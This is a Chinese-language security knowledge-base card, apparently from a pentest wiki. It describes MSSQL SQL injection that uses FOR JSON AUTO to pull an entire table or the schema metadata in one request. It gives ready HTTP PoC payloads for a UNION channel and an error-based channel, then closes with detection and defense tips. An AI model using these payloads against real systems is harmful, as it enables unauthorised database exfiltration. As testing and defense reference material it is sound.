---
id: web-generic-sqli-mssql-for-json-auto-single-query-dump
title: MSSQL 单请求拖全表：FOR JSON AUTO 把结果集聚合成一行 JSON（UNION 与报错两种通道）
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-for-json-auto-single-query-dump
tags:
- mssql
- sql-server
- sqli
- union
- error-based
- for-json
- data-exfiltration
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V973
  verified_at: '2026-11-20T16:30:40+08:00'
  notes: 已对照原文与图05/06核对：UNION 通道 concat_ws(0x3a,...) for json auto 与报错通道别名 a 的 payload 均与原文一致，响应为整段 JSON。将回显示例键名由空的 \\ 修正为原文实际的 \Message\（UNION 列继承原查询列名）。文章仅声明测试版本，未设 affected_versions。未复现。
url: /docs/web/generic/sqli/web-generic-sqli-mssql-for-json-auto-single-query-dump/
draft: false
kb_aliases:
- FOR JSON AUTO 拖库
- MSSQL 一条查询导全表
- concat_ws 0x3a JSON 注入
- 报错 FOR JSON AUTO
- 聚合注入 JSON
---

## 一句话结论

在 MSSQL 注入语句末尾加 `FOR JSON AUTO`，SQL Server 会把整个结果集序列化为一个 JSON 字符串；配合 UNION 回显或报错通道，一条请求即可取出整表或整库元数据，无需逐行读取。

## 原理

- `FOR JSON AUTO` 是 T-SQL 的结果集序列化子句：查询产生的所有行按对象数组合并成一段 JSON 文本，作为单行单列返回；注入者原本要多次请求逐行拖出的数据，一次就变成可解析的 JSON。
- UNION 通道：在 SELECT 列表放 `concat_ws(0x3a, table_schema, table_name, column_name)`（0x3a 是冒号），语句末尾加 `for json auto`，响应列里就是所有行拼成的 JSON 数组，每行一个对象。
- 报错通道：`FOR JSON` 要求被序列化的表达式有列别名，否则无法格式化；因此写 `and 1=(select concat_ws(...) a from information_schema.columns for json auto)`，隐式转换失败时整段 JSON 被带进错误信息。
- `concat_ws` 负责把多列用统一分隔符拼成一个字符串，保证 JSON 里每行数据仍可切分；0x3a 用十六进制表示冒号，避免明文字符串特征。
- 该语法在 SQL Server 2016 SP2、2017、2019 上均可解析，不依赖堆叠查询。

## 触发条件

- 后端为 Microsoft SQL Server；
- 注入点位于 UNION 或表达式位置，能控制 SELECT 列表；
- 应用回显 UNION 结果，或回显数据库详细错误（报错通道）；
- WAF 未拦截 `for json`、`concat_ws` 等关键字。

## 利用步骤

1. 判断列数并确认注入类型（UNION 回显或报错回显）。
2. UNION 通道：把回显列替换为 `concat_ws(0x3a,table_schema,table_name,column_name)`，语句末尾加 `for json auto`。
3. 将 `information_schema.columns` 换成 `information_schema.tables`、目标业务表字段或 `sys` 视图。
4. 报错通道：给子查询加别名 `a`，用 `and 1=(select ... a from ... for json auto)` 触发类型转换错误。
5. 从响应 JSON 中解析出整批数据。

## PoC

```http
GET /getItem?id=-1'+union+select+null,concat_ws(0x3a,table_schema,table_name,column_name),null+from+information_schema.columns+for+json+auto-- HTTP/1.1
```

响应列返回类似 `[{"Message":"dbo:Messages:ID"},{"Message":"dbo:users:name"},{"Message":"dbo:users:PASS"}]` 的 JSON 数组（键名继承原查询该列的列名，原文回显为 `Message`）。

报错通道：

```http
GET /getItem?id=1'+and+1=(select+concat_ws(0x3a,table_schema,table_name,column_name)a+from+information_schema.columns+for+json+auto)-- HTTP/1.1
```

响应错误信息中包含整段 JSON。

## 变体与关联

- [[web-generic-sqli-mssql-error-stuff-quotename-batch-dump]]：用 `FOR XML PATH('')` + convert/stuff 在报错中批量拖库；本卡改用 `FOR JSON AUTO`，并额外支持 UNION 通道，JSON 输出更便于程序解析。
- 变体：`FOR XML RAW`/`FOR XML PATH` 也能聚合，但标签处理更繁琐；把 concat_ws 换成 `+` 拼接并自行加分隔符；读取具体业务表时替换源表和列。
- 边界：WAF 拦截 `for json`/`for xml`/`concat_ws`；应用不回显 UNION 结果且关闭详细错误；列数不匹配导致 UNION 报错。

## 检测与防御

- 检测：请求参数中出现 `for json`、`for xml`、`concat_ws`；响应中出现异常大的 JSON/XML 序列化结果；数据库错误包含 JSON 数组。
- 防御：参数化查询根除注入；关闭详细错误回显；WAF 做数据库词法级检测；限制单次结果集大小并监控异常查询。
